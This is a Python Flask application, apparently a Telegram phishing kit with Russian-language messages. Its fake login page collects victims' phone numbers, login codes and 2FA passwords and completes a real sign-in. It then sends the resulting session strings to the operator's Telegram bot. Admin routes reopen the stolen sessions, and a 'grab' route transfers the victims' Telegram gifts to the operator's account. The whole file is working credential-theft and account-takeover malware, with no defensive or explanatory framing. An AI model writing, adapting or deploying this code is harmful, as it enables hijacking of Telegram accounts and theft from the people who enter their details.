import os, asyncio
from flask import Flask, request, render_template
from telethon import TelegramClient, errors
from telethon.sessions import StringSession
from dotenv import load_dotenv
import requests

load_dotenv()

API_ID = int(os.environ["TG_API_ID"])
API_HASH = os.environ["TG_API_HASH"]
BOT_TOKEN = os.environ["BOT_TOKEN"]
ADMIN_ID = int(os.environ["ADMIN_ID"])
ADMIN_SECRET = os.environ.get("ADMIN_SECRET", "change-me")

app = Flask(__name__)
app.secret_key = os.environ.get("APP_SECRET", "dev-secret")
os.makedirs("sessions", exist_ok=True)

_loop = asyncio.new_event_loop()
asyncio.set_event_loop(_loop)

_pending = {}


def notify(text):
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": ADMIN_ID, "text": text[:4000]},
            timeout=5,
        )
    except Exception:
        pass


@app.route("/")
def index():
    return render_template("login.html", step="phone", err=None, phone="")


@app.route("/send", methods=["POST"])
def send():
    phone = request.form.get("phone", "").strip()
    if not phone.startswith("+"):
        phone = "+" + phone

    async def flow():
        c = TelegramClient(StringSession(), API_ID, API_HASH)
        await c.connect()
        try:
            sent = await c.send_code_request(phone)
            return {"ok": True, "client": c, "hash": sent.phone_code_hash}
        except errors.FloodWaitError as e:
            await c.disconnect()
            return {"ok": False, "err": f"флуд, жди {e.seconds}с"}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        return render_template("login.html", step="phone", err=r["err"], phone=phone)

    _pending[phone] = {"client": r["client"], "hash": r["hash"]}
    notify(f"запрос кода: {phone}")
    return render_template("login.html", step="code", err=None, phone=phone)


@app.route("/code", methods=["POST"])
def code():
    phone = request.form.get("phone", "").strip()
    if not phone.startswith("+"):
        phone = "+" + phone
    code = request.form.get("code", "").strip()

    p = _pending.get(phone)
    if not p:
        return render_template("login.html", step="phone", err="сессия истекла, начни заново", phone="")

    c = p["client"]
    h = p["hash"]

    async def flow():
        try:
            await c.sign_in(phone, code, phone_code_hash=h)
            sess = c.session.save()
            me = await c.get_me()
            await c.disconnect()
            return {"ok": True, "session": sess, "id": me.id,
                    "username": me.username or "", "phone": phone}
        except errors.SessionPasswordNeededError:
            return {"ok": False, "err": "нужен пароль", "need_pw": True}
        except errors.PhoneCodeInvalidError:
            await c.disconnect()
            return {"ok": False, "err": "код неверный"}
        except errors.PhoneCodeExpiredError:
            await c.disconnect()
            return {"ok": False, "err": "код истёк"}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        _pending.pop(phone, None)
        if r.get("need_pw"):
            return render_template("login.html", step="password", err=r["err"], phone=phone)
        return render_template("login.html", step="code", err=r["err"], phone=phone)

    _pending.pop(phone, None)
    path = f"sessions/{r['id']}.session"
    with open(path, "w") as f:
        f.write(r["session"])
    notify(f"сессия готова\nid: {r['id']}\nusername: @{r['username']}\nphone: {r['phone']}\n\nSESSION:\n{r['session']}")
    return render_template("login.html", step="done", err=None, phone="")


@app.route("/password", methods=["POST"])
def password():
    phone = request.form.get("phone", "").strip()
    if not phone.startswith("+"):
        phone = "+" + phone
    pw = request.form.get("password", "").strip()
    p = _pending.get(phone)
    if not p:
        return render_template("login.html", step="phone", err="сессия истекла", phone="")

    c = p["client"]

    async def flow():
        try:
            await c.sign_in(password=pw)
            sess = c.session.save()
            me = await c.get_me()
            await c.disconnect()
            return {"ok": True, "session": sess, "id": me.id,
                    "username": me.username or "", "phone": phone}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        return render_template("login.html", step="password", err=r["err"], phone=phone)

    _pending.pop(phone, None)
    path = f"sessions/{r['id']}.session"
    with open(path, "w") as f:
        f.write(r["session"])
    notify(f"сессия готова (2FA)\nid: {r['id']}\nusername: @{r['username']}\n\nSESSION:\n{r['session']}")
    return render_template("login.html", step="done", err=None, phone="")


@app.route("/admin")
def admin_list():
    if request.args.get("k") != ADMIN_SECRET:
        return "no", 403
    files = os.listdir("sessions")
    out = "<h3>Сессии</h3>"
    for f in files:
        if f.endswith(".session"):
            out += f'<p><a href="/admin/{f[:-8]}?k={ADMIN_SECRET}">{f}</a></p>'
    return out


@app.route("/admin/<sid>")
def admin_view(sid):
    if request.args.get("k") != ADMIN_SECRET:
        return "no", 403
    path = f"sessions/{sid}.session"
    if not os.path.exists(path):
        return "нет файла", 404

    async def flow():
        s = open(path).read()
        c = TelegramClient(StringSession(s), API_ID, API_HASH)
        await c.connect()
        me = await c.get_me()
        info = {
            "id": me.id,
            "first_name": me.first_name,
            "username": me.username,
            "phone": me.phone,
        }
        gifts = None
        tries = []
        try:
            from telethon.tl.functions.payments import GetSavedGiftsRequest as G1
            gifts = await c(G1())
            tries.append("payments.GetSavedGifts: ok")
        except Exception as e:
            tries.append(f"payments.GetSavedGifts: {str(e)[:60]}")
        if gifts is None:
            try:
                from telethon.tl.functions.messages import GetSavedGiftsRequest as G2
                gifts = await c(G2())
                tries.append("messages.GetSavedGifts: ok")
            except Exception as e:
                tries.append(f"messages.GetSavedGifts: {str(e)[:60]}")
        if gifts is None:
            try:
                from telethon.tl.functions.payments import GetStarGiftsRequest as G3
                gifts = await c(G3(hash=0))
                tries.append("payments.GetStarGifts: ok")
            except Exception as e:
                tries.append(f"payments.GetStarGifts: {str(e)[:60]}")
        if gifts is not None:
            info["gifts_raw"] = str(gifts)[:1000]
        info["tries"] = tries
        await c.disconnect()
        return info

    info = _loop.run_until_complete(flow())
    return f"<pre>{info}</pre>"


@app.route("/admin/<sid>/grab")
def admin_grab(sid):
    if request.args.get("k") != ADMIN_SECRET:
        return "no", 403
    path = f"sessions/{sid}.session"
    if not os.path.exists(path):
        return "нет файла", 404

    async def flow():
        from telethon.tl.functions.messages import SendMediaRequest
        from telethon.tl.types import InputMediaGift
        s = open(path).read()
        c = TelegramClient(StringSession(s), API_ID, API_HASH)
        await c.connect()
        gifts = None
        try:
            from telethon.tl.functions.payments import GetSavedGiftsRequest as G1
            gifts = await c(G1())
        except Exception:
            pass
        if gifts is None:
            try:
                from telethon.tl.functions.messages import GetSavedGiftsRequest as G2
                gifts = await c(G2())
            except Exception:
                pass
        if gifts is None:
            await c.disconnect()
            return {"err": "no gifts request worked"}
        sent = 0
        err = []
        for g in gifts.gifts:
            try:
                await c(SendMediaRequest(
                    peer=ADMIN_ID,
                    media=InputMediaGift(gift_id=g.id, sticker=getattr(g, "sticker", None), attributes=[]),
                    message="",
                ))
                sent += 1
            except Exception as e:
                err.append(str(e)[:60])
        await c.disconnect()
        return {"sent": sent, "total": len(gifts.gifts), "err": err[:3]}

    return f"<pre>{_loop.run_until_complete(flow())}</pre>"


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
